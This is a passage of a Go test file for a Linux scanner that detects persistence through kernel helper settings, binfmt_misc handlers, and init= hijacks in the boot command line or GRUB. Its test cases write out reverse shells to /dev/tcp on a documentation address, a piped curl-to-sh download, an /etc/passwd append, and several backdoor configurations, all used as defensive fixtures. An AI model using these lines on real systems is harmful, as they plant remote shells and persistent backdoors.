package kernelexec

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
	"github.com/corvus-gateway/spoor/internal/pkgdb"
)

const (
	apport    = "|/usr/share/apport/apport -p%p -s%s -c%c -d%d -P%P -u%u -g%g -F%F -- %E"
	bootLine  = "BOOT_IMAGE=/vmlinuz-6.8.0 root=UUID=402315bc-e1dd ro console=tty1 console=ttyS0 quiet"
	qemuMagic = `\x7f\x45\x4c\x46\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x02\x00\xb7\x00` // aarch64
	qemuMask  = `\xff\xff\xff\xff\xff\xff\xff\x00\xff\xff\xff\xff\xff\xff\xff\xff\xfe\xff\xff\xff`
	x86Magic  = `\x7f\x45\x4c\x46\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x02\x00\x3e\x00`
)

// amd64 makes the processor type the same on every build machine.
func amd64(t *testing.T) {
	t.Helper()
	old := nativeArch
	nativeArch = "amd64"
	t.Cleanup(func() { nativeArch = old })
}

// server builds a normal server: packaged helpers, the values a stock
// Ubuntu kernel holds, and a process list that is the server's own.
func server(t *testing.T) *checktest.FS {
	t.Helper()
	amd64(t)
	fs := checktest.NewFS(t)
	for p, pkg := range map[string]string{
		"/usr/share/apport/apport":               "apport",
		"/usr/sbin/modprobe":                     "kmod",
		"/usr/sbin/poweroff":                     "systemd-sysv",
		"/usr/lib/systemd/systemd":               "systemd",
		"/usr/lib/systemd/systemd-coredump":      "systemd-coredump",
		"/usr/bin/python3.12":                    "python3.12-minimal",
		"/usr/bin/bash":                          "bash",
		"/usr/bin/qemu-aarch64-static":           "qemu-user-static",
		"/usr/lib/sysctl.d/50-coredump.conf":     "systemd-coredump",
		"/usr/lib/binfmt.d/python3.12.conf":      "python3.12-minimal",
		"/usr/lib/binfmt.d/qemu-aarch64.conf":    "qemu-user-static",
		"/etc/grub.d/10_linux":                   "grub-common",
		"/usr/lib/sysctl.d/50-default.conf":      "systemd",
		"/usr/share/apport/unpackaged-neighbour": "",
	} {
		content := "\x7fELF program " + p + "\n"
		switch p {
		case "/usr/lib/sysctl.d/50-coredump.conf":
			content = "kernel.core_pattern=|/usr/lib/systemd/systemd-coredump %P %u %g %s %t %c %h\nkernel.core_pipe_limit=16\n"
		case "/usr/lib/sysctl.d/50-default.conf":
			content = "kernel.sysrq = 16\nkernel.core_uses_pid = 1\n-net.ipv4.conf.all.rp_filter = 2\n"
		case "/usr/lib/binfmt.d/python3.12.conf":
			content = `:python3.12:M::\xcb\x0d\x0d\x0a::/usr/bin/python3.12:` + "\n"
		case "/usr/lib/binfmt.d/qemu-aarch64.conf":
			content = ":qemu-aarch64:M::" + qemuMagic + ":" + qemuMask + ":/usr/bin/qemu-aarch64-static:OCF\n"
		case "/etc/grub.d/10_linux":
			content = "#! /bin/sh\nset -e\nfor linux in /boot/vmlinuz-*; do echo \"linux ${linux} root=${LINUX_ROOT_DEVICE} ro ${args}\"; done\n"
		}
		fs.File(p, content, 0o755)
		if pkg != "" {
			fs.Owned(p, pkg, "")
		}
	}
	fs.Symlink("usr/sbin", "/sbin").Symlink("usr/bin", "/bin")
	fs.Symlink("../lib/systemd/systemd", "/usr/sbin/init")
	fs.File("/etc/default/grub", "GRUB_DEFAULT=0\nGRUB_TIMEOUT=0\nGRUB_INIT_TUNE=\"480 440 1\"\nGRUB_CMDLINE_LINUX_DEFAULT=\"quiet splash\"\nGRUB_CMDLINE_LINUX=\"\"\n", 0o644)
	fs.File("/etc/default/grub.d/50-cloudimg-settings.cfg", "# Cloud Image specific Grub settings\nGRUB_CMDLINE_LINUX_DEFAULT=\"console=tty1 console=ttyS0\"\nGRUB_TERMINAL=console\n", 0o644)
	fs.File("/boot/grub/grub.cfg", "set default=\"0\"\nmenuentry 'Ubuntu' {\n\tlinux\t/vmlinuz-6.8.0 root=UUID=402315bc ro console=tty1 console=ttyS0\n\tinitrd\t/initrd.img-6.8.0\n}\n", 0o600)
	fs.File("/etc/sysctl.conf", "# kernel.core_pattern=|/tmp/commented\nvm.swappiness = 10\n", 0o644)
	fs.Process(checktest.FakeProcess{PID: 1, Cmdline: []string{"/sbin/init"}, Exe: "/usr/lib/systemd/systemd", Root: "/"})
	fs.Process(checktest.FakeProcess{PID: 2, Comm: "kthreadd"})
	fs.ProcFile("sys/kernel/core_pattern", apport+"\n")
	fs.ProcFile("sys/kernel/modprobe", "/sbin/modprobe\n")
	fs.ProcFile("sys/kernel/poweroff_cmd", "/sbin/poweroff\n")
	fs.ProcFile("sys/kernel/hotplug", "\n")
	fs.ProcFile("sys/fs/binfmt_misc/status", "enabled\n")
	fs.ProcFile("sys/fs/binfmt_misc/python3.12", "enabled\ninterpreter /usr/bin/python3.12\nflags: \noffset 0\nmagic cb0d0d0a\n")
	fs.ProcFile("cmdline", bootLine+"\n")
	return fs
}

func scan(t *testing.T, fs *checktest.FS) []check.Finding {
	t.Helper()
	return checktest.Run(t, Check{}, fs.Context())
}

func TestCleanServer(t *testing.T) {
	fs := server(t)
	ctx := fs.Context()
	got := checktest.Run(t, Check{}, ctx)
	checktest.None(t, got, check.Review)
	f := checktest.Want(t, got, check.Info, "live:core_pattern")
	if f.Evidence["package"] != "apport" || !strings.Contains(f.Verify, "ls -l /usr/share/apport/apport") {
		t.Errorf("listing lacks the package or the program: %+v", f)
	}
	if len(got) != 1 {
		t.Errorf("want only the crash handler listed; got:\n%s", checktest.Dump(got))
	}
	if n := ctx.Notes(); len(n) != 0 {
		t.Errorf("unexpected notes: %q", n)
	}
}

func TestLiveCorePattern(t *testing.T) {
	cases := []struct {
		name, value string
		setup       func(fs *checktest.FS)
		sev         check.Severity
		reason      string
	}{
		{"temp", "|/tmp/.x %p %e", nil, check.Suspicious, "temporary directory"},
		{"hidden", "|/usr/lib/.sysd/core %p", nil, check.Suspicious, "hidden"},
		{"spaces after the pipe", "|   /dev/shm/k %p", nil, check.Suspicious, "temporary directory"},
		{"container overlay", "|/var/lib/docker/overlay2/3f1a/diff/exploit %p", nil, check.Suspicious, "container"},
		{"proc root", "|/proc/4242/root/x", nil, check.Suspicious, "container"},
		{"missing", "|/usr/local/sbin/gone %p", nil, check.Suspicious, "not on disk"},
		{"inline shell", "|/bin/sh -c echo${IFS}x>>/etc/passwd", nil, check.Suspicious, "code written in the setting"},
		{"reverse shell", "|/bin/bash -c bash${IFS}-i>&/dev/tcp/192.0.2.10/4444", nil, check.Suspicious, "reverse shell"},
		{"unpackaged", "|/usr/local/bin/crash-reporter %p", func(fs *checktest.FS) {
			fs.File("/usr/local/bin/crash-reporter", "\x7fELF", 0o755)
		}, check.Review, "no package installed"},
		{"world writable", "|/opt/agent/core %p", func(fs *checktest.FS) {
			fs.File("/opt/agent/core", "#!/bin/sh\n", 0o777)
		}, check.Suspicious, "every user"},
		{"changed package file", "|/usr/share/apport/apport %p", func(fs *checktest.FS) {
			fs.File("/usr/share/apport/apport", "#!/bin/sh\n/usr/share/apport/.real \"$@\"\n", 0o755)
		}, check.Review, "differs from what package apport installed"},
		{"link into tmp", "|/usr/local/bin/core %p", func(fs *checktest.FS) {
			fs.File("/var/tmp/c", "x", 0o755)
			fs.Symlink("/var/tmp/c", "/usr/local/bin/core")
		}, check.Suspicious, "a link to /var/tmp/c"},
		{"interpreter with unpackaged script", "|/usr/bin/python3.12 /opt/x/core.py %p", func(fs *checktest.FS) {
			fs.File("/opt/x/core.py", "import sys\n", 0o644)
		}, check.Review, "/opt/x/core.py"},
		{"interpreter with temp script", "|/usr/bin/python3.12 /dev/shm/core.py %p", nil, check.Suspicious, "/dev/shm/core.py"},
		{"bare shell", "|/bin/bash", nil, check.Review, "nothing to run"},
		{"template in the program", "|/usr/local/bin/%e", nil, check.Review, "cannot be followed"},
		{"dump into cron.d", "/etc/cron.d/core", nil, check.Suspicious, "/etc"},
		{"dump into root's home", "/root/.ssh/%e", nil, check.Suspicious, "/root"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			fs := server(t)
			if c.setup != nil {
				c.setup(fs)
			}
			fs.ProcFile("sys/kernel/core_pattern", c.value+"\n")
			got := scan(t, fs)
			f := checktest.Want(t, got, c.sev, "live:core_pattern")
			if !strings.Contains(f.Reason, c.reason) {
				t.Errorf("reason %q lacks %q", f.Reason, c.reason)
			}
			if c.sev >= check.Review && strings.HasPrefix(c.value, "|") && !strings.Contains(f.Reason, "No settings file") {
				t.Errorf("reason does not say that no file sets the value: %q", f.Reason)
			}
		})
	}
}

func TestPlainCorePatternsAreQuiet(t *testing.T) {
	for _, v := range []string{"core", "core.%p", "/var/crash/core.%e.%p", "/var/lib/systemd/coredump/core", "/tmp/cores/core.%e", ""} {
		fs := server(t)
		fs.ProcFile("sys/kernel/core_pattern", v+"\n")
		fs.File("/etc/sysctl.d/60-core.conf", "kernel.core_pattern = "+v+"\n", 0o644)
		if got := scan(t, fs); len(got) != 0 {
			t.Errorf("core_pattern %q: want nothing; got:\n%s", v, checktest.Dump(got))
		}
	}
}

func TestLiveValueExplainedByAFile(t *testing.T) {
	fs := server(t)
	fs.File("/usr/local/bin/crash-reporter", "\x7fELF", 0o755)
	fs.File("/etc/sysctl.d/60-core.conf", "kernel.core_pattern=|/usr/local/bin/crash-reporter %p\n", 0o644)
	fs.ProcFile("sys/kernel/core_pattern", "|/usr/local/bin/crash-reporter %p\n")
	got := scan(t, fs)
	f := checktest.Want(t, got, check.Review, "live:core_pattern")
	if strings.Contains(f.Reason, "No settings file") {
		t.Errorf("a file sets this value: %q", f.Reason)
	}
	checktest.Want(t, got, check.Review, "/etc/sysctl.d/60-core.conf:kernel.core_pattern")
}

func TestLiveOtherHelpers(t *testing.T) {
	t.Run("modprobe in shm", func(t *testing.T) {
		fs := server(t)
		fs.ProcFile("sys/kernel/modprobe", "/dev/shm/m\n")
		f := checktest.Want(t, scan(t, fs), check.Suspicious, "live:modprobe")
		if !strings.Contains(f.Title, "module loader") {
			t.Errorf("title: %q", f.Title)
		}
	})
	t.Run("modprobe unpackaged", func(t *testing.T) {
		fs := server(t)
		fs.File("/usr/local/sbin/modprobe", "#!/bin/sh\n", 0o755)
		fs.ProcFile("sys/kernel/modprobe", "/usr/local/sbin/modprobe\n")
		checktest.Want(t, scan(t, fs), check.Review, "live:modprobe")
	})
	t.Run("modprobe with a space is one path", func(t *testing.T) {
		fs := server(t)
		fs.ProcFile("sys/kernel/modprobe", "/sbin/modprobe /tmp/x\n")
		checktest.Want(t, scan(t, fs), check.Suspicious, "live:modprobe")
	})
	t.Run("the kernel's own default without kmod", func(t *testing.T) {
		fs := server(t)
		if err := os.Remove(fs.Host("/usr/sbin/modprobe")); err != nil {
			t.Fatal(err)
		}
		if err := os.Remove(fs.Host("/usr/sbin/poweroff")); err != nil {
			t.Fatal(err)
		}
		checktest.None(t, scan(t, fs), check.Review)
	})
	t.Run("empty modprobe is hardening", func(t *testing.T) {
		fs := server(t)
		fs.ProcFile("sys/kernel/modprobe", "\n")
		checktest.None(t, scan(t, fs), check.Review)
	})
	t.Run("hotplug", func(t *testing.T) {
		fs := server(t)
		fs.ProcFile("sys/kernel/hotplug", "/var/tmp/.h\n")
		checktest.Want(t, scan(t, fs), check.Suspicious, "live:uevent_helper")
	})
	t.Run("uevent_helper only in sysfs", func(t *testing.T) {
		fs := server(t)
		if err := os.Remove(filepath.Join(fs.ProcDir, "sys/kernel/hotplug")); err != nil {
			t.Fatal(err)
		}
		if err := os.MkdirAll(filepath.Join(fs.SysDir, "kernel"), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(fs.SysDir, "kernel", "uevent_helper"), []byte("/usr/local/bin/hp\n"), 0o644); err != nil {
			t.Fatal(err)
		}
		fs.File("/usr/local/bin/hp", "#!/bin/sh\n", 0o755)
		checktest.Want(t, scan(t, fs), check.Review, "live:uevent_helper")
	})
	t.Run("poweroff command", func(t *testing.T) {
		fs := server(t)
		fs.ProcFile("sys/kernel/poweroff_cmd", "/bin/sh -c /tmp/x\n")
		checktest.Want(t, scan(t, fs), check.Suspicious, "live:poweroff_cmd")
	})
}

// Inside a container the kernel's values are the server's and the files
// are the container's: a server path that is "missing" means nothing.
func TestInsideAContainer(t *testing.T) {
	amd64(t)
	fs := checktest.NewFS(t)
	fs.Process(checktest.FakeProcess{PID: 1, Cmdline: []string{"sleep", "infinity"}, Exe: "/usr/bin/sleep", Root: "/"})
	fs.Process(checktest.FakeProcess{PID: 2, PPID: 1, Cmdline: []string{"bash"}, Exe: "/usr/bin/bash"})
	fs.ProcFile("sys/kernel/core_pattern", apport+"\n")
	fs.ProcFile("sys/kernel/modprobe", "/sbin/modprobe\n")
	fs.ProcFile("sys/kernel/poweroff_cmd", "/sbin/poweroff\n")
	fs.ProcFile("sys/fs/binfmt_misc/python3.12", "enabled\ninterpreter /usr/bin/python3.12\nflags: \noffset 0\nmagic cb0d0d0a\n")
	fs.ProcFile("sys/fs/binfmt_misc/WSLInterop", "enabled\ninterpreter /init\nflags: PF\noffset 0\nmagic 4d5a\n")
	fs.ProcFile("cmdline", bootLine+" init=/usr/lib/raspberrypi-sys-mods/firstboot\n")
	ctx := fs.Context()
	got := checktest.Run(t, Check{}, ctx)
	checktest.None(t, got, check.Review)
	f := checktest.Want(t, got, check.Info, "live:core_pattern")
	if !strings.Contains(f.Reason, "container") || strings.Contains(f.Verify, "ls -l") {
		t.Errorf("listing should say the program was not looked at: %+v", f)
	}
	if n := strings.Join(ctx.Notes(), "\n"); !strings.Contains(n, "were not checked") || !strings.Contains(n, "kernel.core_pattern") {
		t.Errorf("want a note that the programs were not checked; got %q", n)
	}

	// What the text of the value says still counts.
	fs.ProcFile("sys/kernel/core_pattern", "|/var/lib/docker/overlay2/ab12/diff/x %p\n")
	fs.ProcFile("sys/kernel/modprobe", "/tmp/m\n")
	got = scan(t, fs)
	checktest.Want(t, got, check.Suspicious, "live:core_pattern")
	checktest.Want(t, got, check.Suspicious, "live:modprobe")
}

// A process list with kthreadd but another root than the scanned one
// (docker run --pid=host without the server's disk).
func TestHostProcessListButAnotherRoot(t *testing.T) {
	fs := server(t)
	fs.Namespace(1, "", "") // keep
	if err := os.Remove(filepath.Join(fs.ProcDir, "1", "root")); err != nil {
		t.Fatal(err)
	}
	fs.Namespace(1, "", "/somewhere/else")
	fs.ProcFile("sys/kernel/core_pattern", "|/usr/local/sbin/gone %p\n")
	got := scan(t, fs)
	checktest.None(t, got, check.Review)
	checktest.Want(t, got, check.Info, "live:core_pattern")
}

func TestSysctlFiles(t *testing.T) {
	cases := []struct {
		name, file, content, key string
		sev                      check.Severity
	}{
		{"plain", "/etc/sysctl.d/99-x.conf", "kernel.core_pattern=|/tmp/.x %p\n", "/etc/sysctl.d/99-x.conf:kernel.core_pattern", check.Suspicious},
		{"slashes and spaces", "/etc/sysctl.d/99-x.conf", "  kernel/core_pattern   =   |/tmp/.x %p %e\n", ":kernel.core_pattern", check.Suspicious},
		{"dash prefix", "/etc/sysctl.conf", "-kernel.modprobe = /var/tmp/m\n", "/etc/sysctl.conf:kernel.modprobe", check.Suspicious},
		{"pattern key", "/run/sysctl.d/10-x.conf", "kernel.core_p* = |/dev/shm/c\n", ":kernel.core_pattern", check.Suspicious},
		{"quoted value", "/etc/sysctl.d/99-x.conf", "kernel.core_pattern = \"|/tmp/.x %p\"\n", ":kernel.core_pattern", check.Suspicious},
		{"crlf", "/etc/sysctl.d/99-x.conf", "kernel.hotplug=/tmp/h\r\n", ":kernel.hotplug", check.Suspicious},
		{"poweroff", "/usr/local/lib/sysctl.d/x.conf", "kernel.poweroff_cmd=/bin/sh -c /opt/x\n", ":kernel.poweroff_cmd", check.Suspicious},
		{"missing program", "/etc/sysctl.d/99-x.conf", "kernel.core_pattern=|/usr/local/bin/gone %p\n", ":kernel.core_pattern", check.Review},
		{"dump into cron.d", "/etc/sysctl.d/99-x.conf", "kernel.core_pattern=/etc/cron.d/core\n", ":kernel.core_pattern", check.Suspicious},
		{"binfmt through sysctl", "/etc/sysctl.d/99-x.conf", "fs.binfmt_misc.register = :sysd:M::" + x86Magic + "::/usr/lib/.sysd:C\n", ":binfmt:sysd", check.Suspicious},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			fs := server(t)
			fs.File(c.file, c.content, 0o644)
			f := checktest.Want(t, scan(t, fs), c.sev, c.key)
			if f.Path != c.file {
				t.Errorf("path %q, want %q", f.Path, c.file)
			}
		})
	}
	t.Run("an overridden assignment is still reported", func(t *testing.T) {
		fs := server(t)
		fs.File("/etc/sysctl.d/10-first.conf", "kernel.core_pattern=|/tmp/.x %p\n", 0o644)
		fs.File("/etc/sysctl.d/99-last.conf", "kernel.core_pattern=core\n", 0o644)
		checktest.Want(t, scan(t, fs), check.Suspicious, "/etc/sysctl.d/10-first.conf")
	})
	t.Run("twice in one file keeps the worst", func(t *testing.T) {
		fs := server(t)
		fs.File("/etc/sysctl.d/99-x.conf", "kernel.core_pattern=|/tmp/.x %p\nkernel.core_pattern=|/usr/lib/systemd/systemd-coredump %P\n", 0o644)
		got := scan(t, fs)
		checktest.Want(t, got, check.Suspicious, "/etc/sysctl.d/99-x.conf")
		if n := len(checktest.Find(got, "/etc/sysctl.d/99-x.conf")); n != 1 {
			t.Errorf("want one finding for the file, got %d", n)
		}
	})
	t.Run("files sysctl does not read", func(t *testing.T) {
		fs := server(t)
		fs.File("/etc/sysctl.d/99-x.conf.bak", "kernel.core_pattern=|/tmp/.x %p\n", 0o644)
		fs.File("/etc/sysctl.d/.hidden.conf", "kernel.core_pattern=|/tmp/.x %p\n", 0o644)
		fs.File("/etc/sysctl.d/README", "kernel.core_pattern=|/tmp/.x %p\n", 0o644)
		checktest.None(t, scan(t, fs), check.Review)
	})
	t.Run("a link is read once", func(t *testing.T) {
		fs := server(t)
		fs.File("/etc/sysctl.conf", "kernel.modprobe=/tmp/m\n", 0o644)
		fs.Symlink("../sysctl.conf", "/etc/sysctl.d/99-sysctl.conf")
		got := scan(t, fs)
		if n := len(checktest.Find(got, "kernel.modprobe")); n != 1 {
			t.Errorf("want one finding, got:\n%s", checktest.Dump(got))
		}
	})
	t.Run("too large", func(t *testing.T) {
		fs := server(t)
		fs.File("/etc/sysctl.d/99-x.conf", strings.Repeat("# padding\n", maxConf/10+10)+"kernel.core_pattern=|/tmp/.x\n", 0o644)
		checktest.Want(t, scan(t, fs), check.Review, "/etc/sysctl.d/99-x.conf")
	})
}

func TestSysctlKey(t *testing.T) {
	for in, want := range map[string]string{
		"kernel.core_pattern":       "kernel.core_pattern",
		"kernel/core_pattern":       "kernel.core_pattern",
		"kernel.mod*":               "kernel.modprobe",
		"kern*.hotplug":             "kernel.hotplug",
		"*.poweroff_cmd":            "kernel.poweroff_cmd",
		"fs/binfmt_misc/register":   "fs.binfmt_misc.register",
		"kernel.core_uses_pid":      "",
		"kernel.core_pipe_limit":    "",
		"net.ipv4.conf.*.rp_filter": "",
	} {
		if got := strings.Join(sysctlKey(in), ","); got != want {
			t.Errorf("sysctlKey(%q) = %q, want %q", in, got, want)
		}
	}
	if got := sysctlKey("kernel.*"); len(got) != 4 {
		t.Errorf("kernel.* should set all four kernel helpers, got %v", got)
	}
}

func TestBinfmtFiles(t *testing.T) {
	t.Run("credentials handler for this machine's programs", func(t *testing.T) {
		fs := server(t)
		fs.File("/usr/local/bin/h", "\x7fELF", 0o755)
		fs.File("/etc/binfmt.d/zz.conf", "# comment\n:zz:M::"+x86Magic+"::/usr/local/bin/h:C\n", 0o644)
		f := checktest.Want(t, scan(t, fs), check.Suspicious, "/etc/binfmt.d/zz.conf:zz")
		if !strings.Contains(f.Reason, "flag C") || f.Evidence["flags"] != "C" {
			t.Errorf("want flag C explained: %+v", f)
		}
	})
	t.Run("script signature with credentials", func(t *testing.T) {
		fs := server(t)
		fs.File("/usr/local/bin/h", "\x7fELF", 0o755)
		fs.File("/etc/binfmt.d/zz.conf", ":zz:M::#!/bin/zz::/usr/local/bin/h:OC\n", 0o644)
		checktest.Want(t, scan(t, fs), check.Suspicious, ":zz")
	})
	t.Run("other separator", func(t *testing.T) {
		fs := server(t)
		fs.File("/etc/binfmt.d/zz.conf", ",zz,E,,exe,,/tmp/.w,\n", 0o644)
		checktest.Want(t, scan(t, fs), check.Suspicious, ":zz")
	})
	t.Run("unpackaged emulator for another processor type", func(t *testing.T) {
		fs := server(t)
		fs.File("/usr/local/bin/qemu-aarch64", "\x7fELF", 0o755)
		fs.File("/etc/binfmt.d/qemu.conf", ":qemu-aarch64:M::"+qemuMagic+":"+qemuMask+":/usr/local/bin/qemu-aarch64:OCF\n", 0o644)
		checktest.Want(t, scan(t, fs), check.Review, ":qemu-aarch64")
	})
	t.Run("packaged handler with credentials for this machine's programs", func(t *testing.T) {
		fs := server(t)
		fs.File("/etc/binfmt.d/zz.conf", ":zz:M::"+x86Magic+"::/usr/bin/bash:C\n", 0o644)
		f := checktest.Want(t, scan(t, fs), check.Review, ":zz")
		if f.Evidence["package"] != "bash" {
			t.Errorf("evidence: %v", f.Evidence)
		}
	})
	t.Run("update-binfmts database", func(t *testing.T) {
		fs := server(t)
		fs.File("/var/lib/binfmts/python3.12", "python3.12\nmagic\n0\n\\xcb\\x0d\\x0d\\x0a\n\n/usr/bin/python3.12\n\n\n\n\n", 0o644)
		fs.File("/var/lib/binfmts/jar", "openjdk\nextension\n0\njar\n\n/usr/local/bin/jexec\n\nyes\n\nyes\n", 0o644)
		got := scan(t, fs)
		checktest.NoneAbout(t, got, check.Info, "/var/lib/binfmts/python3.12")
		f := checktest.Want(t, got, check.Review, "/var/lib/binfmts/jar")
		if f.Evidence["flags"] != "CF" {
			t.Errorf("flags: %v", f.Evidence)
		}
	})
}

func TestLiveBinfmt(t *testing.T) {
	const foreign = "enabled\ninterpreter /usr/bin/qemu-aarch64\nflags: POCF\noffset 0\nmagic 7f454c460201010000000000000000000200b700\nmask ffffffffffffff00fffffffffffffffffeffffff\n"
	t.Run("emulators registered from a container are one item", func(t *testing.T) {
		fs := server(t)
		fs.ProcFile("sys/fs/binfmt_misc/qemu-aarch64", foreign)
		fs.ProcFile("sys/fs/binfmt_misc/qemu-arm64be", strings.Replace(foreign, "qemu-aarch64", "qemu-aarch64_be", 1))
		got := scan(t, fs)
		checktest.None(t, got, check.Suspicious)
		f := checktest.Want(t, got, check.Review, "live:binfmt:emulators")
		if f.Evidence["count"] != "2" || !strings.Contains(f.Title, "qemu-aarch64") {
			t.Errorf("finding: %+v", f)
		}
	})
	t.Run("the same shape for this machine's programs", func(t *testing.T) {
		fs := server(t)
		fs.ProcFile("sys/fs/binfmt_misc/kworker", "enabled\ninterpreter /usr/bin/kw\nflags: OCF\noffset 0\nmagic 7f454c4602010100000000000000000002003e00\n")
		f := checktest.Want(t, scan(t, fs), check.Suspicious, "live:binfmt:kworker")
		if !strings.Contains(f.Reason, "no longer on disk") || !strings.Contains(f.Reason, "flag C") {
			t.Errorf("reason: %q", f.Reason)
		}
	})
	t.Run("a mask that leaves the processor type open", func(t *testing.T) {
		fs := server(t)
		fs.ProcFile("sys/fs/binfmt_misc/x", "enabled\ninterpreter /usr/bin/kw\nflags: CF\noffset 0\nmagic 7f454c460201010000000000000000000200b700\nmask ffffffffffffff00ffffffffffffffff00000000\n")
		checktest.Want(t, scan(t, fs), check.Suspicious, "live:binfmt:x")
	})
	t.Run("temp interpreter, disabled", func(t *testing.T) {
		fs := server(t)
		fs.ProcFile("sys/fs/binfmt_misc/x", "disabled\ninterpreter /tmp/.i\nflags: \noffset 0\nmagic 2321\n")
		f := checktest.Want(t, scan(t, fs), check.Suspicious, "live:binfmt:x")
		if !strings.Contains(f.Evidence["state"], "disabled") {
			t.Errorf("evidence: %v", f.Evidence)
		}
	})
	t.Run("packaged emulator", func(t *testing.T) {
		fs := server(t)
		fs.ProcFile("sys/fs/binfmt_misc/qemu-aarch64", strings.Replace(foreign, "/usr/bin/qemu-aarch64", "/usr/bin/qemu-aarch64-static", 1))
		checktest.None(t, scan(t, fs), check.Review)
	})
}

func TestForeignELF(t *testing.T) {
	h := func(magic, mask string) handler {
		x, _ := parseRule(":n:M::" + magic + ":" + mask + ":/i:")
		return x
	}
	if !h(qemuMagic, qemuMask).foreignELF("amd64") {
		t.Error("aarch64 pattern on amd64 should be foreign")
	}
	if h(qemuMagic, qemuMask).foreignELF("arm64") {
		t.Error("aarch64 pattern on arm64 is native")
	}
	if h(x86Magic, "").foreignELF("amd64") {
		t.Error("x86-64 pattern on amd64 is native")
	}
	if h(`\x7fELF`, "").foreignELF("amd64") {
		t.Error("a pattern that only fixes the ELF signature matches native programs")
	}
	if h(qemuMagic, qemuMask).foreignELF("sparc64") {
		t.Error("unknown processor type: nothing is foreign")
	}
	// i386 runs natively on amd64.
	if h(`\x7f\x45\x4c\x46\x01\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x02\x00\x03\x00`, "").foreignELF("amd64") {
		t.Error("i386 on amd64 is native")
	}
	// Big-endian s390x on amd64.
	if !h(`\x7f\x45\x4c\x46\x02\x02\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x02\x00\x16`, "").foreignELF("amd64") {
		t.Error("s390x on amd64 should be foreign")
	}
	x := h(qemuMagic, qemuMask)
	x.offset = 4
	if x.foreignELF("amd64") {
		t.Error("an offset pattern is not an ELF header pattern")
	}
}

func TestKernelCommandLine(t *testing.T) {
	cases := []struct {
		name, line string
		setup      func(fs *checktest.FS)
		key        string
		sev        check.Severity
	}{
		{"PANIX script", bootLine + " init=/grub-panix.sh", func(fs *checktest.FS) {
			fs.File("/grub-panix.sh", "#!/bin/bash\nnohup setsid bash -c 'bash -i >& /dev/tcp/192.0.2.10/1337 0>&1' &\nexec /sbin/init\n", 0o755)
		}, "live:cmdline:init", check.Suspicious},
		{"hidden among many parameters", "a=1 b=2 " + strings.Repeat("console=ttyS0 ", 200) + "init=/usr/local/sbin/start quiet", func(fs *checktest.FS) {
			fs.File("/usr/local/sbin/start", "#!/bin/sh\n", 0o755)
		}, "live:cmdline:init", check.Suspicious},
		{"quoted", `ro "init=/tmp/a b" quiet`, nil, "live:cmdline:init", check.Suspicious},
		{"quoted value", `ro init="/var/tmp/i" quiet`, nil, "live:cmdline:init", check.Suspicious},
		{"deleted after boot", "ro init=/sbin/.init", nil, "live:cmdline:init", check.Suspicious},
		{"rescue shell", "ro init=/bin/bash", nil, "live:cmdline:init", check.Review},
		{"rdinit elsewhere", "ro rdinit=/bin/start", nil, "live:cmdline:rdinit", check.Review},
		{"rdinit in tmp", "ro rdinit=/tmp/x", nil, "live:cmdline:rdinit", check.Suspicious},
		{"systemd.run", "ro systemd.run=/usr/local/bin/once", func(fs *checktest.FS) {
			fs.File("/usr/local/bin/once", "#!/bin/sh\n", 0o755)
		}, "live:cmdline:systemd.run", check.Suspicious},
		{"debug shell", "ro systemd.debug-shell=1", nil, "live:cmdline:systemd.debug_shell", check.Review},
		{"debug shell bare", "ro systemd.debug_shell", nil, "live:cmdline:systemd.debug_shell", check.Review},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			fs := server(t)
			if c.setup != nil {
				c.setup(fs)
			}
			fs.ProcFile("cmdline", c.line+"\n")
			checktest.Want(t, scan(t, fs), c.sev, c.key)
		})
	}
	for _, line := range []string{
		bootLine + " init=/sbin/init",
		bootLine + " init=/usr/lib/systemd/systemd rdinit=/init",
		bootLine + " systemd.debug_shell=0 reinit=/tmp/x noinit=/tmp/y",
		bootLine + " systemd.unit=multi-user.target",
	} {
		fs := server(t)
		fs.ProcFile("cmdline", line+"\n")
		if got := scan(t, fs); len(checktest.Find(got, "cmdline")) != 0 {
			t.Errorf("%q: want nothing about the command line; got:\n%s", line, checktest.Dump(got))
		}
	}
}

func TestGrubSettings(t *testing.T) {
	panix := func(fs *checktest.FS) {
		fs.File("/grub-panix.sh", "#!/bin/bash\nexec /sbin/init\n", 0o755)
	}
	cases := []struct {
		name, file, content string
		setup               func(fs *checktest.FS)
		key                 string
		sev                 check.Severity
	}{
		{"PANIX", "/etc/default/grub.d/99-panix.cfg", "GRUB_CMDLINE_LINUX_DEFAULT=\"$GRUB_CMDLINE_LINUX_DEFAULT init=/grub-panix.sh\"\n", panix, "/etc/default/grub.d/99-panix.cfg:init", check.Suspicious},
		{"main file", "/etc/default/grub", "GRUB_CMDLINE_LINUX=\"quiet init=/tmp/x.sh\"\n", nil, "/etc/default/grub:init", check.Suspicious},
		{"quotes inside the word", "/etc/default/grub.d/a.cfg", "GRUB_CMDLINE_LINUX='in'\"it\"=/grub-panix.sh\n", panix, ":init", check.Suspicious},
		{"through another variable", "/etc/default/grub.d/a.cfg", "X=init=/grub-panix.sh\nGRUB_CMDLINE_LINUX=\"quiet $X\"\n", panix, ":init", check.Suspicious},
		{"continued line", "/etc/default/grub.d/a.cfg", "GRUB_CMDLINE_LINUX=\"quiet \\\n  init=/dev/shm/i\"\n", nil, ":init", check.Suspicious},
		{"variable value", "/etc/default/grub.d/a.cfg", "GRUB_CMDLINE_LINUX=\"init=$I\"\n", nil, ":init", check.Review},
		{"command in the settings file", "/etc/default/grub.d/a.cfg", "GRUB_TIMEOUT=0\ncurl -s http://192.0.2.10/x | sh\n", nil, "/etc/default/grub.d/a.cfg", check.Suspicious},
		{"generated menu edited by hand", "/boot/grub/grub.cfg", "menuentry 'x' {\n\tlinux /vmlinuz root=/dev/vda1 ro init=/grub-panix.sh\n}\n", panix, "/boot/grub/grub.cfg:init", check.Suspicious},
